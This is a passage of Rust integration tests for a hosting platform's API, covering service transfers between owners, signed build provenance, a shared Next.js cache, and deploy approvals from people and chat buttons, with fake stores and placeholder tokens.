    let (svc2, _) = image_service(&w, "api", json!({"port": 80})).await;
    let (st, _) = call(&w.api, "POST", &format!("/v1/apps/services/{}/move", svc2["id"].as_str().unwrap()), Some(json!({"project": other}))).await;
    assert_eq!(st, StatusCode::CONFLICT);
}

/// The tokens that name a service by its id, as rolld answers from roll-access: `seen` is what an
/// offer or an accept finds, `late` what was made after they looked.
#[derive(Default)]
struct IdTokens {
    seen: Mutex<Vec<String>>,
    late: Mutex<Vec<String>>,
    /// The next revoke fails (the access store away).
    away: std::sync::atomic::AtomicBool,
}

impl apps_control::integrations::ServiceGrants for IdTokens {
    fn naming(&self, _service: &str) -> anyhow::Result<Vec<String>> {
        Ok(self.seen.lock().clone())
    }

    fn revoke_naming(&self, _service: &str, _why: &str) -> anyhow::Result<usize> {
        anyhow::ensure!(!self.away.swap(false, Ordering::SeqCst), "the access store is away");
        Ok(self.seen.lock().drain(..).count() + self.late.lock().drain(..).count())
    }
}

/// Moving a service to another owner's project (Heroku's `apps:transfer`): offered, then accepted
/// once by the target. It lands stopped: nothing that ran before still runs, and nothing starts
/// until its new owner resumes it. It arrives without its old owner's links, `roll://` references,
/// followed tag and tokens that name it by id, with nothing of theirs named to its new owner, and
/// with its custom domains to prove again by TXT. A log follow its old owner opened ends at the
/// accept, a rollback brings back no variable they removed, and a Git URL's branch isn't followed.
/// A grant without admin on the target can't accept it; an accept whose after-steps failed is
/// finished by accepting again, and nothing is resumed before; a cancelled or expired transfer
/// can't be accepted.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_service_is_transferred_to_another_owner_who_accepts_it() {
    let w = world_full(|_| {}, false, |d| d.secrets = Arc::new(BindsRefs)).await;
    let tokens = Arc::new(IdTokens::default());
    w.apps.set_service_grants(tokens.clone());
    let theirs = w.ws.create("usr_bob", "bobs", "", None).unwrap().id;
    let beta = w.ws.create("", "beta", "", None).unwrap().id;
    let (svc, _) = image_service(&w, "api", json!({"port": 80, "min_instances": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let (web, _) = image_service(&w, "web", json!({"port": 80})).await;
    let web = web["id"].as_str().unwrap().to_string();
    // What only means something to its old owner: a database link, another service's link to it,
    // a roll:// reference, a tag it follows; and a custom domain, verified.
    assert_eq!(call(&w.api, "PUT", &format!("/v1/apps/services/{id}/links/postgres/main"), Some(json!({}))).await.0, StatusCode::OK);
    assert_eq!(call(&w.api, "PUT", &format!("/v1/apps/services/{web}/links/service/{id}"), Some(json!({}))).await.0, StatusCode::OK);
    let env = format!("/v1/apps/services/{id}/environments/production");
    // A deployment went live with a variable its old owner then removed.
    call(&w.api, "PATCH", &format!("{env}/variables"), Some(json!({"set": {"PLAIN": "kept", "GONE": "its old owner's"}}))).await;
    let (_, with_gone) = call(&w.api, "POST", &format!("{env}/redeploy"), Some(json!({}))).await;
    let with_gone = settled(&w, &id, "production", with_gone["id"].as_str().unwrap()).await;
    assert_eq!(with_gone["status"], "active", "{with_gone}");
    let with_gone = with_gone["id"].as_str().unwrap().to_string();
    call(&w.api, "PATCH", &format!("{env}/variables"), Some(json!({"unset": ["GONE"]}))).await;
    call(&w.api, "PATCH", &format!("{env}/variables"), Some(json!({"set": {"API_KEY": "roll://production/stripe"}}))).await;
    assert_eq!(call(&w.api, "PUT", &env, Some(json!({"follow_tag": true}))).await.1["follow_tag"], true);
    let (_, d) = call(&w.api, "POST", &format!("{env}/domains"), Some(json!({"hostname": "api.example.com"}))).await;
    w.dns.add("api.example.com", "CNAME", d["target"].as_str().unwrap());
    assert_eq!(call(&w.api, "POST", &format!("{env}/domains/api.example.com/verify"), None).await.1["status"], "active");
    let running = |w: &World| w.fake.instances(&id).into_iter().filter(|(_, _, st)| *st == FakeState::Running).count();
    for _ in 0..200 {
        if running(&w) == 1 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(running(&w), 1, "it runs, with its old project's secrets");

    let offer = format!("/v1/apps/services/{id}/transfer");
    assert_eq!(call(&w.api, "POST", &offer, Some(json!({"project": beta}))).await.0, StatusCode::CONFLICT, "the same owner's project is a move");
    // A token that names it by its id would reach it wherever it goes: it holds the offer, named.
    tokens.seen.lock().push("ci (tok_1)".into());
    let (st, e) = call(&w.api, "POST", &offer, Some(json!({"project": theirs}))).await;
    assert!(st == StatusCode::CONFLICT && e.to_string().contains("ci (tok_1)"), "{st} {e}");
    tokens.seen.lock().clear();
    let (st, t) = call(&w.api, "POST", &offer, Some(json!({"project": theirs}))).await;
    assert_eq!((st, t["state"].as_str()), (StatusCode::CREATED, Some("pending")), "{t}");
    assert_eq!(t["expires_at"].as_i64().unwrap() - t["created_at"].as_i64().unwrap(), 7 * 86_400_000);
    let tid = t["id"].as_str().unwrap().to_string();
    assert_eq!(call(&w.api, "POST", &offer, Some(json!({"project": theirs}))).await.0, StatusCode::CONFLICT, "one offer at a time");
    // Whoever decides on it reads who offers it, where its code comes from and what would run.
    let (_, incoming) = call(&w.api, "GET", &format!("/v1/apps/projects/{theirs}/transfers"), None).await;
    assert_eq!((incoming[0]["id"].as_str(), incoming[0]["offered"]["source"]["image"].as_str()), (Some(tid.as_str()), Some("nginx:1.27")), "{incoming}");
    assert_eq!(incoming[0]["offered"]["environments"], json!(["production"]), "{incoming}");

    // Its old owner's admin on apps in its own project isn't the target's.
    let accept = format!("/v1/apps/transfers/{tid}/accept");
    let scope: roll_auth::scope::Scope = serde_json::from_value(json!([{"product": "apps", "resources": [{"project": w.project}], "actions": {"admin": "allow"}}])).unwrap();
    let grant = roll_auth::Grant { id: "tok_t".into(), name: "ci".into(), kind: roll_auth::GrantKind::Token, scope: Arc::new(scope), user: None, ask_otherwise: false, consented: false };
    let mut req = Request::builder().method("POST").uri(&accept).body(Body::empty()).unwrap();
    req.extensions_mut().insert(grant);
    req.extensions_mut().insert(roll_auth::Operator);
    assert_eq!(w.api.clone().oneshot(req).await.unwrap().status(), StatusCode::FORBIDDEN);
    // A token made to name it since the offer holds the accept too, counted (it's not the
    // acceptor's to read).
    tokens.seen.lock().push("ci (tok_2)".into());
    let (st, e) = call(&w.api, "POST", &accept, None).await;
    assert!(st == StatusCode::CONFLICT && e.to_string().contains("1 token") && !e.to_string().contains("tok_2"), "{st} {e}");
    tokens.seen.lock().clear();

    // Its old owner follows its log, from before the accept.
    let follow = w.api.clone().oneshot(Request::builder().uri(format!("{env}/logs?follow=1")).body(Body::empty()).unwrap()).await.unwrap();
    assert_eq!(follow.status(), StatusCode::OK);
    // One made after the accept looked is revoked as it lands. The access store is away the
    // first time: the service has moved and stopped all the same, and accepting again finishes.
    tokens.late.lock().push("ci (tok_3)".into());
    tokens.away.store(true, Ordering::SeqCst);
    assert_eq!(call(&w.api, "POST", &accept, None).await.0, StatusCode::INTERNAL_SERVER_ERROR);
    assert_eq!(call(&w.api, "GET", &format!("/v1/apps/services/{id}"), None).await.1["project"], theirs.as_str());
    assert_eq!(running(&w), 0, "nothing that ran with its old project's secrets still runs");
    // The follow ended there: nothing its new owner's instances print reaches its old owner.
    assert!(tokio::time::timeout(Duration::from_secs(5), follow.into_body().collect()).await.is_ok(), "a log follow opened before the accept ends with it");
    // Until what follows the accept is done (that token is still live), nothing is resumed.
    tokens.away.store(true, Ordering::SeqCst);
    assert_eq!(call(&w.api, "PUT", &env, Some(json!({"paused": false}))).await.0, StatusCode::SERVICE_UNAVAILABLE);
    assert_eq!(running(&w), 0);
    let (st, moved) = call(&w.api, "POST", &accept, None).await;
    assert_eq!((st, moved["project"].as_str()), (StatusCode::OK, Some(theirs.as_str())), "{moved}");
    assert!(tokens.late.lock().is_empty(), "the token that named it by id is revoked");
    // What went is said without naming anything of its old owner's.
    let said = moved.to_string();
    assert!(said.contains("1 link to its old owner's resources") && said.contains("following its image's tag"), "{moved}");
    assert!(!said.contains("postgres main") && !said.contains(&web) && !said.contains(&w.project), "{moved}");
    assert!(moved["left_out"][0].as_str().unwrap().contains("API_KEY"), "{moved}");
    assert_eq!((&moved["domains"], &moved["paused"], &moved["source"]["kind"]), (&json!(["api.example.com"]), &json!(["production"]), &json!("image")), "{moved}");
    assert_eq!(call(&w.api, "POST", &accept, None).await.0, StatusCode::CONFLICT, "accepted once");
    assert_eq!(call(&w.api, "GET", &format!("/v1/apps/services/{id}/links"), None).await.1, json!([]));
    assert_eq!(call(&w.api, "GET", &format!("/v1/apps/services/{web}/links"), None).await.1, json!([]));
    let vars = call(&w.api, "GET", &format!("{env}/variables"), None).await.1.to_string();
    assert!(vars.contains("PLAIN") && !vars.contains("API_KEY"), "{vars}");
    // Its domain's CNAME still points here from before: only the new token's TXT proves it.
    let verify = format!("{env}/domains/api.example.com/verify");
    let custom = call(&w.api, "POST", &verify, None).await.1;
    assert_eq!((custom["status"].as_str(), custom["record"].as_str()), (Some("pending"), Some("both")), "{custom}");
    w.dns.add("_roll-challenge.api.example.com", "TXT", custom["token"].as_str().unwrap());
    assert_eq!(call(&w.api, "POST", &verify, None).await.1["status"], "active");
    let on = |p: &str| w.ws.get(roll_workspace::Scope::All, p).unwrap().resources.into_iter().any(|r| r.kind == roll_workspace::Kind::Service && r.r#ref == id);
    assert!(on(&theirs) && !on(&w.project), "its card went over");
    let (_, ours) = call(&w.api, "GET", &format!("/v1/apps/projects/{}/transfers", w.project), None).await;
    assert_eq!(ours[0]["state"], "accepted", "the old side sees it went: {ours}");

    // It stays stopped, following nothing, until its new owner resumes it.
    let e = call(&w.api, "GET", &env, None).await.1;
    assert_eq!((&e["paused"], &e["follow_tag"]), (&json!(true), &json!(false)), "{e}");
    assert_eq!(call(&w.api, "POST", &format!("{env}/deploys"), Some(json!({}))).await.0, StatusCode::CONFLICT, "paused: nothing deploys");
    w.apps.live(&id, "production").tick().await;
    assert_eq!(running(&w), 0);
    assert_eq!(call(&w.api, "PUT", &env, Some(json!({"paused": false}))).await.0, StatusCode::OK);
    for _ in 0..200 {
        w.apps.live(&id, "production").tick().await;
        if running(&w) == 1 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(running(&w), 1, "resumed by its new owner: it runs again");
    // A rollback to what was live at its old owner's runs that image with the variables as they
    // are: what they removed before offering it (and the roll:// reference) doesn't come back.
    let (st, back) = call(&w.api, "POST", &format!("{env}/deploys/{with_gone}/rollback"), Some(json!({}))).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{back}");
    assert_eq!(settled(&w, &id, "production", back["id"].as_str().unwrap()).await["status"], "active");
    let vars = call(&w.api, "GET", &format!("{env}/variables"), None).await.1.to_string();
    assert!(vars.contains("PLAIN") && !vars.contains("GONE") && !vars.contains("API_KEY"), "{vars}");

    // Offered back, then cancelled: neither side can accept or cancel it again.
    let (_, back) = call(&w.api, "POST", &offer, Some(json!({"project": w.project}))).await;
    let bid = back["id"].as_str().unwrap().to_string();
    let (st, c) = call(&w.api, "POST", &format!("/v1/apps/transfers/{bid}/cancel"), None).await;
    assert_eq!((st, c["state"].as_str()), (StatusCode::OK, Some("cancelled")), "{c}");
    assert_eq!(call(&w.api, "POST", &format!("/v1/apps/transfers/{bid}/cancel"), None).await.0, StatusCode::CONFLICT);
    assert_eq!(call(&w.api, "POST", &format!("/v1/apps/transfers/{bid}/accept"), None).await.0, StatusCode::CONFLICT);
    // One past its week reads as expired and can't be accepted.
    let now = code_sql::now_ms();
    let old = apps_control::store::Transfer {
        id: "trf_old".into(),
        service: id.clone(),
        service_name: "api".into(),
        from_project: theirs.clone(),
        to_project: w.project.clone(),
        by: None,
        offered_by: None,
        created_at: now - 8 * 86_400_000,
        expires_at: now - 86_400_000,
        state: "pending".into(),
        decided_by: None,
        decided_at: None,
        settling: false,
        stopped: false,
        revoked: false,
        offered: None,
    };
    w.apps.store.offer_transfer(&old).unwrap();
    let all = call(&w.api, "GET", &format!("/v1/apps/services/{id}/transfers"), None).await.1;
    assert_eq!(all.as_array().unwrap().iter().find(|t| t["id"] == "trf_old").unwrap()["state"], "expired", "{all}");
    assert_eq!(call(&w.api, "POST", "/v1/apps/transfers/trf_old/accept", None).await.0, StatusCode::CONFLICT);
    assert_eq!(call(&w.api, "GET", &format!("/v1/apps/services/{id}"), None).await.1["project"], theirs.as_str());

    // A Git URL's branch is still its old owner's to push to: accepted, its environment follows
    // none, so what they push after isn't built and put live with its new project's secrets.
    let git = Arc::new(GitHost::default());
    git.commit(&[("package.json", r#"{"name":"site","scripts":{"start":"node server.js"}}"#), ("server.js", "require('http')")]);
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://{}/git/acme/site", listener.local_addr().unwrap());
    let app = code_git::router(git.clone(), code_git::ServerConfig::default());
    tokio::spawn(async move { axum::serve(listener, app).await.unwrap() });
    let (_, site) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "git", "url": url} }))).await;
    let site_id = site["id"].as_str().unwrap().to_string();
    settled(&w, &site_id, "production", site["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let (_, t) = call(&w.api, "POST", &format!("/v1/apps/services/{site_id}/transfer"), Some(json!({"project": theirs}))).await;
    let (st, moved) = call(&w.api, "POST", &format!("/v1/apps/transfers/{}/accept", t["id"].as_str().unwrap()), None).await;
    assert!(st == StatusCode::OK && moved["source"]["kind"] == "git" && moved["dropped"].to_string().contains("following its repository's branch main"), "{st} {moved}");
    git.commit(&[("package.json", r#"{"name":"site","scripts":{"start":"node server.js"}}"#), ("server.js", "require('http') // theirs")]);
    let site_env = format!("/v1/apps/services/{site_id}/environments/production");
    let (st, e) = call(&w.api, "PUT", &site_env, Some(json!({"paused": false}))).await;
    assert_eq!((st, &e["branch"]), (StatusCode::OK, &Value::Null), "{e}");
    assert!(w.apps.watch_git().await.is_empty(), "its old owner's push isn't deployed here");
}

/// Provenance on roll's builds (SLSA v1): a build's image has a DSSE envelope whose statement names
/// the source, revision and image digest, signed with the project's `roll_key`; an image roll
/// didn't build has none.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_build_has_signed_provenance() {
    use base64::Engine;
    use p256::ecdsa::signature::Verifier;
    use p256::pkcs8::DecodePublicKey;
    let w = world().await;
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    let dep = svc["environments"][0]["latest"]["id"].as_str().unwrap().to_string();
    let d = settled(&w, &id, "production", &dep).await;
    let (st, env) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/deploys/{dep}/provenance"), None).await;
    assert_eq!(st, StatusCode::OK, "{env}");
    let b64 = base64::engine::general_purpose::STANDARD;
    let payload = b64.decode(env["payload"].as_str().unwrap()).unwrap();
    let statement: Value = serde_json::from_slice(&payload).unwrap();
    assert_eq!(statement["predicateType"], "https://slsa.dev/provenance/v1");
    assert_eq!(statement["subject"][0]["name"], d["image"], "{statement}");
    assert_eq!(statement["predicate"]["buildDefinition"]["externalParameters"]["source"]["repo"], "acme/site");
    assert_eq!(statement["predicate"]["runDetails"]["metadata"]["invocationId"], dep.as_str());
    let (_, signing) = call(&w.api, "GET", &format!("/v1/apps/projects/{}/signing", w.project), None).await;
    let key = p256::ecdsa::VerifyingKey::from_public_key_pem(signing["roll_key"].as_str().unwrap()).unwrap();
    let sig = p256::ecdsa::Signature::from_der(&b64.decode(env["signatures"][0]["sig"].as_str().unwrap()).unwrap()).unwrap();
    assert!(key.verify(&apps_control::provenance::pae(apps_control::provenance::PAYLOAD_TYPE, &payload), &sig).is_ok(), "signed with the project's roll key");
    // An image roll didn't build has none.
    let (img, d) = image_service(&w, "api", json!({"port": 80})).await;
    let iid = img["id"].as_str().unwrap();
    let (st, _) = call(&w.api, "GET", &format!("/v1/apps/services/{iid}/environments/production/deploys/{}/provenance", d["id"].as_str().unwrap()), None).await;
    assert_eq!(st, StatusCode::NOT_FOUND);
}

/// Next.js across instances and after sleep (Vercel's ISR and Data Cache, OpenNext's): a Next 16
/// build gets roll's adapter and its instances the cache's address and token (sealed); what one
/// writes another reads, a deployment's pages its own and the fetch cache every deployment's; an
/// invalidated tag expires an entry at once (a path's own tag too, through a purge) or, with an
/// expiry, makes it stale; another environment's token reads none of it; a closed environment
/// gets none.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn next_shares_its_cache_between_instances() {
    let w = world_full(|_| {}, true, |_| {}).await;
    w.code.push("e5e5e5e5e5e5", "site", &[("package.json", r#"{"name":"site","scripts":{"build":"next build","start":"next start"},"dependencies":{"next":"16.4.6","react":"19.3.1"}}"#), ("app/page.tsx", "")]);
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    let env = format!("/v1/apps/services/{id}/environments/production");
    settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    call(&w.api, "PATCH", &format!("{env}/variables"), Some(json!({"set": {"FAKE_ECHO": "ROLL_NEXT_CACHE_URL,ROLL_NEXT_CACHE_TOKEN"}}))).await;
    let (_, d) = call(&w.api, "POST", &format!("{env}/redeploy"), Some(json!({}))).await;
    let d = settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    let dep = d["id"].as_str().unwrap().to_string();
    assert!(d["plan"]["next_cache"] == true && d["plan"]["dockerfile"].as_str().unwrap_or_default().contains("NEXT_ADAPTER_PATH=/opt/roll-next/adapter.js"), "{d}");
    assert!(d["plan"]["next_deployment_id"].as_str().is_some_and(|i| i.starts_with("nb_")), "its build's Next.js id, for skew protection: {d}");
    let (_, body) = visit_deployment(&w, &host(&svc["environments"][0]["url"]), &dep).await;
    let token = body["vars"]["ROLL_NEXT_CACHE_TOKEN"].as_str().unwrap_or_else(|| panic!("{body}")).to_string();
    assert!(token.starts_with("rlr_") && body["vars"]["ROLL_NEXT_CACHE_URL"].as_str().unwrap_or_default().ends_with("/_roll/next"), "{body}");
    assert!(!call(&w.api, "GET", &format!("{env}/variables"), None).await.1.to_string().contains(&token), "sealed");
    let send = |method: &'static str, path: String, token: String, body: &'static str, headers: Vec<(&'static str, String)>| {
        let mut b = Request::builder().method(method).uri(format!("/_roll/next{path}")).header("authorization", format!("Bearer {token}"));
        for (k, v) in headers {
            b = b.header(k, v);
        }
        let (public, req) = (w.public.clone(), b.body(Body::from(body)).unwrap());
        async move {
            let r = public.oneshot(req).await.unwrap();
            let (st, h) = (r.status(), r.headers().clone());
            (st, h, String::from_utf8(r.into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap())
        }
    };
    let tags = |t: &[&str]| percent_encoding::utf8_percent_encode(&serde_json::to_string(t).unwrap(), percent_encoding::NON_ALPHANUMERIC).to_string();
    let page = format!("/d.{dep}/{}", "a".repeat(64));
    let data = format!("/data/{}", "b".repeat(64));
    let soft = || vec![("x-roll-soft-tags", tags(&["_N_T_/layout", "_N_T_/blog/hello"]))];
    assert_eq!(send("GET", page.clone(), token.clone(), "", soft()).await.0, StatusCode::NOT_FOUND);
    assert_eq!(send("PUT", page.clone(), token.clone(), "<html>hello</html>", vec![("x-roll-tags", tags(&["posts"]))]).await.0, StatusCode::NO_CONTENT);
    assert_eq!(send("PUT", data.clone(), token.clone(), "{\"price\":1}", vec![("x-roll-tags", tags(&["prices"])), ("x-roll-expire", "3600".into())]).await.0, StatusCode::NO_CONTENT);
    let (st, h, b) = send("GET", page.clone(), token.clone(), "", soft()).await;
    assert_eq!((st, b.as_str(), h.get("x-roll-stale")), (StatusCode::OK, "<html>hello</html>", None));
    assert_eq!(send("GET", format!("/d.dep_other/{}", "a".repeat(64)), token.clone(), "", vec![]).await.0, StatusCode::NOT_FOUND, "another deployment's pages are its own");
    assert_eq!(send("GET", "/d.x/..%2F".into(), token.clone(), "", vec![]).await.0, StatusCode::BAD_REQUEST);
    // `revalidateTag("posts", "max")`: stale, served while it's made again.
    assert_eq!(send("POST", "/tags".into(), token.clone(), r#"{"tags": ["posts"], "expire": 3600}"#, vec![("content-type", "application/json".into())]).await.0, StatusCode::NO_CONTENT);
    let (st, h, _) = send("GET", page.clone(), token.clone(), "", soft()).await;
    assert_eq!((st, h.get("x-roll-stale").map(|v| v.to_str().unwrap())), (StatusCode::OK, Some("1")));
    // A purge of its path: its own tag expired, gone for every instance.
    let (st, _) = call(&w.api, "POST", &format!("{env}/cache/purge"), Some(json!({"paths": ["/blog/hello"]}))).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(send("GET", page.clone(), token.clone(), "", soft()).await.0, StatusCode::NOT_FOUND, "revalidatePath");
    // `revalidateTag("prices")`: expired at once.
    assert_eq!(send("GET", data.clone(), token.clone(), "", vec![]).await.2, "{\"price\":1}");
    send("POST", "/tags".into(), token.clone(), r#"{"tags": ["prices"]}"#, vec![]).await;
    assert_eq!(send("GET", data.clone(), token.clone(), "", vec![]).await.0, StatusCode::NOT_FOUND);
    // Written again after the invalidation: fresh.
    send("PUT", data.clone(), token.clone(), "{\"price\":2}", vec![("x-roll-tags", tags(&["prices"]))]).await;
    assert_eq!(send("GET", data.clone(), token.clone(), "", vec![]).await.2, "{\"price\":2}");
    // Another environment's token reads none of it; a wrong one nothing at all.
    let other = w.apps.store.next_cache_token(&id, "staging").unwrap();
    assert_eq!(send("GET", data.clone(), other, "", vec![]).await.0, StatusCode::NOT_FOUND);
    assert_eq!(send("GET", data.clone(), "rlr_nope".into(), "", vec![]).await.0, StatusCode::UNAUTHORIZED);
    // A closed environment's instances get none (a fork's code would fill the fetch cache).
    call(&w.api, "PUT", &env, Some(json!({"egress": {"mode": "roll"}}))).await;
    let (_, d) = call(&w.api, "POST", &format!("{env}/deploys"), Some(json!({"closed": true}))).await;
    let d = settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    let (_, body) = visit_deployment(&w, &host(&svc["environments"][0]["url"]), d["id"].as_str().unwrap()).await;
    assert!(body["vars"].get("ROLL_NEXT_CACHE_TOKEN").is_none(), "{body}");
}

/// Deploy approvals (GitHub Environments' required reviewers): with `approvals: 1`, a person's
/// deploy waits at ready; putting it live without an approval is a 409; its author's approval
/// and a token's don't count; another person's puts it live.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_deploy_waits_for_another_persons_approval() {
    let w = world().await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let env = format!("/v1/apps/services/{id}/environments/production");
    let as_person = |method: &'static str, path: String, user: Option<&'static str>, body: Value| {
        let mut req = Request::builder().method(method).uri(path).header("content-type", "application/json").body(Body::from(body.to_string())).unwrap();
        if let Some(u) = user {
            req.extensions_mut().insert(roll_auth::SignedIn { user: u.into(), handle: u.into(), admin: true, code_owner: None, session: "ses_1".into() });
        }
        let api = w.api.clone();
        async move {
            let resp = api.oneshot(req).await.unwrap();
            let st = resp.status();
            (st, serde_json::from_slice::<Value>(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null))
        }
    };
    assert_eq!(call(&w.api, "PUT", &env, Some(json!({"approvals": 4}))).await.0, StatusCode::BAD_REQUEST);
    let (st, e) = call(&w.api, "PUT", &env, Some(json!({"approvals": 1}))).await;
    assert_eq!((st, &e["approvals"]), (StatusCode::OK, &json!(1)), "{e}");
    let live_before = e["active"]["id"].clone();
    // Ada deploys: it waits at ready.
    let (st, d) = as_person("POST", format!("{env}/deploys"), Some("usr_ada"), json!({})).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{d}");
    let dep = d["id"].as_str().unwrap().to_string();
    assert_eq!(settled(&w, &id, "production", &dep).await["status"], "ready");
    assert_eq!(call(&w.api, "GET", &env, None).await.1["active"]["id"], live_before);
    // Nothing of it runs with production's values before it's approved, its own URL included.
    assert!(!w.fake.instances(&id).iter().any(|(_, d, _)| *d == dep), "{:?}", w.fake.instances(&id));
    let own = format!("{}--{}", dep.strip_prefix("dep_").unwrap(), host(&svc["environments"][0]["url"]));
    assert_ne!(visit(&w, &own, "/").await.0, StatusCode::OK, "its own URL waits too");
    // Not live without an approval; not with its author's, nor without a person.
    assert_eq!(call(&w.api, "POST", &format!("{env}/deploys/{dep}/rollback"), Some(json!({"keep_variables": true}))).await.0, StatusCode::CONFLICT);
    assert_eq!(as_person("POST", format!("{env}/deploys/{dep}/approve"), Some("usr_ada"), json!({})).await.0, StatusCode::FORBIDDEN);
    assert_eq!(as_person("POST", format!("{env}/deploys/{dep}/approve"), None, json!({})).await.0, StatusCode::FORBIDDEN);
    // Grace approves: it goes live.
    let (st, a) = as_person("POST", format!("{env}/deploys/{dep}/approve"), Some("usr_grace"), json!({})).await;
    assert_eq!(st, StatusCode::OK, "{a}");
    assert_eq!(a["approved_by"], json!(["usr_grace"]));
    let live = a["live"].as_str().unwrap_or_else(|| panic!("{a}")).to_string();
    assert_eq!(settled(&w, &id, "production", &live).await["status"], "active");
    let (_, one) = call(&w.api, "GET", &format!("{env}/deploys/{dep}"), None).await;
    assert_eq!(one["approved_by"], json!(["usr_grace"]), "{one}");
    // A later approval doesn't put it live again: only the one that made the count acts.
    let (st, again) = as_person("POST", format!("{env}/deploys/{dep}/approve"), Some("usr_bob"), json!({})).await;
    assert_eq!((st, &again["live"]), (StatusCode::OK, &Value::Null), "{again}");
    assert_eq!(call(&w.api, "GET", &env, None).await.1["active"]["id"], json!(live));
}

/// Answering from Slack or Discord: a project's `chat` target posts a waiting deployment as a card
/// with Approve, and a press (verified, and named a person, by roll code's chat ops) is the
/// approve route called through the gate as that person: the author's is refused as their own,
/// someone the gate doesn't let call roll apps (or whose company requires a sign-in a press isn't)
/// changes nothing, and another person's puts it live. A card answers once, for what it showed:
/// two presses at once make one deployment, and a build's card found after a newer one went live
/// puts nothing back.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_press_in_chat_approves_a_waiting_deploy_as_the_person() {
    use apps_control::integrations::{ChatBinder, ChatCard, ChatError, ChatInstall, ChatOps, ChatPress};
    #[derive(Default)]
    struct FakeChat {
        posted: Mutex<Vec<(String, String, ChatCard)>>,
        edited: Mutex<Vec<(String, ChatCard)>>,
    }
    #[async_trait]
    impl ChatOps for FakeChat {
        async fn install(&self, install: &str, by: &ChatBinder) -> anyhow::Result<Option<ChatInstall>> {
            Ok((install == "chi_1" && *by == ChatBinder::Operator).then(|| ChatInstall { platform: "slack".into(), team: "Acme".into() }))
        }
        async fn post(&self, install: &str, channel: &str, card: &ChatCard) -> Result<String, ChatError> {
            let mut posted = self.posted.lock();
            posted.push((install.into(), channel.into(), card.clone()));
            Ok(format!("msg-{}", posted.len()))
        }
        async fn update(&self, _install: &str, _channel: &str, message: &str, card: &ChatCard) -> Result<(), ChatError> {
            self.edited.lock().push((message.into(), card.clone()));
            Ok(())
        }
    }
    // The people roll's accounts know: admins (who may use roll apps), someone who may not, and
    // nobody else.
    struct People;
    impl roll_auth::Sessions for People {
        fn cookie(&self) -> &str {
            "roll_session"
        }
        fn resolve<'a>(&'a self, _: &'a str) -> roll_auth::BoxFuture<'a, Result<Option<roll_auth::Session>, String>> {
            Box::pin(async { Ok(None) })
        }
        fn person<'a>(&'a self, user: &'a str) -> roll_auth::BoxFuture<'a, Result<Option<roll_auth::SignedIn>, String>> {
            let p = |admin| roll_auth::SignedIn { user: user.into(), handle: user.into(), admin, code_owner: None, session: String::new() };
            Box::pin(async move {
                Ok(match user {
                    "usr_ada" | "usr_grace" | "usr_keyed" => Some(p(true)),
                    "usr_mallory" => Some(p(false)),
                    _ => None,
                })
            })
        }
        // Keyed's company requires signing in with a passkey.
        fn acting_lacks<'a>(&'a self, user: &'a str) -> roll_auth::BoxFuture<'a, Result<Option<roll_auth::Missing>, String>> {
            Box::pin(async move { Ok((user == "usr_keyed").then_some(roll_auth::Missing::Passkey)) })
        }
    }
    let w = world().await;
    let chat = Arc::new(FakeChat::default());
    w.apps.set_chat(chat.clone());
    // The API behind a gate, as rolld's is: the operator's token, or a person it looks up.
    let gate = roll_auth::Gate::with_sessions(Some(roll_auth::AdminToken::new("an-operator-token-of-32-characters").unwrap()), Vec::new(), Arc::new(People), roll_auth::Origins::List(Vec::new()), "http://127.0.0.1:1");
    w.apps.set_gated(w.api.clone().layer(axum::middleware::from_fn_with_state(gate, roll_auth::check)));
    let (svc, _) = image_service(&w, "web", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let env = format!("/v1/apps/services/{id}/environments/production");
    let with = |method: &'static str, path: String, body: Value, ext: Option<roll_auth::SignedIn>| {
        let mut req = Request::builder().method(method).uri(path).header("content-type", "application/json").body(Body::from(body.to_string())).unwrap();
        match ext {
            Some(person) => drop(req.extensions_mut().insert(person)),
            None => drop(req.extensions_mut().insert(roll_auth::Operator)),
        }
        let api = w.api.clone();
        async move {
            let resp = api.oneshot(req).await.unwrap();
            let st = resp.status();
            (st, serde_json::from_slice::<Value>(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null))
        }
    };
    assert_eq!(call(&w.api, "PUT", &env, Some(json!({"approvals": 1}))).await.0, StatusCode::OK);
    // The target is made only by its own route, for an install whoever asks administers.
    let targets = format!("/v1/apps/projects/{}/notifications", w.project);
    assert_eq!(call(&w.api, "POST", &targets, Some(json!({"kind": "chat", "url": "https://hooks.slack.com/x"}))).await.0, StatusCode::BAD_REQUEST);
    let bind = format!("/v1/apps/projects/{}/chat", w.project);
